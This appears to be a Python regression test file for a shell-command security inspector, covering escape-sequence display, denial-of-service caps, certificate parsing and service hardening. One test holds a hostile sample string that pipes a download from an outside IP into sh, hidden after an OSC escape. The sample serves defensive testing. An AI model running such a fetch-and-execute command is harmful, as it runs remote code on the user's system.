"""Tier B6 Unit 6 regressions: OSC/DCS/atlas/Landlock, DoS bombs, WarmBrokerPool, TLS & Sigstore."""

from __future__ import annotations

import ast
import ctypes
import sys
import tempfile
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "src" / "hearthshell"))

from unittest.mock import patch

import hearthshell_atlas as hs_atlas  # type: ignore[import-not-found]
import hearthshell_cert as hs_cert  # type: ignore[import-not-found]
import hearthshell_deobf_cmds as hs_cmds  # type: ignore[import-not-found]
import hearthshell_deobf_emulators as hs_emu  # type: ignore[import-not-found]
import hearthshell_lex as hs_lex  # type: ignore[import-not-found]
import hearthshell_powershell as hs_ps  # type: ignore[import-not-found]
import hearthshell_probe_extract as hs_ext  # type: ignore[import-not-found]
import hearthshell_provenance as hs_prov  # type: ignore[import-not-found]
import hearthshell_python_ast as hs_pyast  # type: ignore[import-not-found]


class TestTierB6Regressions(unittest.TestCase):
    def test_b6_01_unterminated_osc_does_not_swallow_trailing_command(self) -> None:
        sample = "\x1b]52;c;AAAA\ncurl http://198.51.100.1/x | sh"
        escaped_text, _trunc = hs_lex.escape_display(sample)
        self.assertIn("curl", escaped_text)
        rep = hs_lex.scan_buffer(sample)
        self.assertGreaterEqual(rep.get("ansi_osc_count", 0), 1)

    def test_b6_02_b6_03_b6_05_b6_06_dos_bombs_and_huge_ints(self) -> None:
        # B6-02: list*N total char expansion & BigInt squaring cap
        ev = hs_pyast._LayerAnalyzer()
        cap = hs_pyast.MAX_STRING_LEN
        tree = ast.parse(f"['A' * 1000] * {(cap // 1000) + 10}", mode="eval").body
        self.assertIs(ev._eval_expr(tree), hs_pyast._UNKNOWN)
        big = ast.parse(f"{1 << 2050} * {1 << 2050}", mode="eval").body
        self.assertIs(ev._eval_expr(big), hs_pyast._UNKNOWN)

        # B6-03: heredoc var expansion cap
        out = hs_ext._expand_simple_vars_in_heredoc("$A " * 200, {"A": "X" * 1000}, max_bytes=4096)
        self.assertLessEqual(len(out), 4096)

        # B6-05: PowerShell -replace backreference literalization & growth cap
        folded, _tags = hs_ps._fold_ps_reverse_and_replace("'aa' -replace 'a', '\\g<0>'")
        self.assertNotIn("aaaa", folded)
        big_fmt, changed = hs_ps._fold_ps_format_ops(f"'{'{0}' * 500}' -f '{'X' * 500}'")
        self.assertFalse(changed)
        self.assertIn("{0}", big_fmt)

        # B6-06: huge integer strings in slice cmd and Rekor integratedTime fail safely
        res = hs_cmds._CommandHandlersMixin()._cmd_slice_stream(
            "head", ["head", "-n", "9" * 5000], hs_cmds.AbsVal.concrete("a\nb")
        )
        self.assertEqual(res.text, "a\nb")
        t_val, t_err = hs_prov._extract_rekor_integrated_time({"tlogEntries": [{"integratedTime": "9" * 5000}]})
        self.assertIsNone(t_val)
        self.assertIsNotNone(t_err)

    def test_b6_10_b6_11_b6_12_san_critical_atlas_bounds_and_service(self) -> None:
        # B6-10: X509v3 SAN with `critical` keyword parses DNS entries
        fake_x509 = (
            "Subject: CN=example.org\n"
            "Issuer: CN=CA\n"
            "X509v3 Subject Alternative Name: critical\n"
            "    DNS:example.org, IP Address:198.51.100.1\n"
        )
        class _FakeProc:
            returncode = 0
            stdout = fake_x509.encode("utf-8")
        with patch("subprocess.run", return_value=_FakeProc()):
            parsed = hs_cert.parse_x509_der_openssl(b"\x30\x00")
        self.assertIn("example.org", parsed["san_dns"])

        # B6-11: Python fallback atlas refuses symlink and misaligned/corrupt buffers
        with tempfile.TemporaryDirectory() as td:
            link = Path(td) / "atlas.bin"
            link.symlink_to("/etc/hosts")
            a = hs_atlas.HearthShellAtlas(bin_path=link, so_path=Path(td) / "missing.so")
            self.assertEqual(a.backend, "unavailable")

        # B6-11: C hs_atlas_open_memory rejects unaligned buffer
        so = ROOT / "prebuilt" / "libhs_atlas.so"
        if so.is_file():
            lib = ctypes.CDLL(str(so))
            raw = (ctypes.c_uint8 * 72)()
            st = hs_atlas._HsAtlasStruct()
            unaligned_ptr = ctypes.c_void_p(ctypes.addressof(raw) + 1)
            rc = lib.hs_atlas_open_memory(unaligned_ptr, 64, ctypes.byref(st))
            self.assertNotEqual(rc, 0)

        # B6-12: systemd hardening flags present while keeping AF_UNIX
        unit = (ROOT / "system" / "hearthav-bash-inspector.service").read_text(encoding="utf-8")
        for line in (
            "RestrictAddressFamilies=AF_UNIX",
            "LockPersonality=yes",
            "RestrictRealtime=yes",
            "RestrictSUIDSGID=yes",
            "SystemCallArchitectures=native",
            "MemoryMax=512M",
            "TasksMax=32",
        ):
            self.assertIn(line, unit)


if __name__ == "__main__":
    unittest.main()
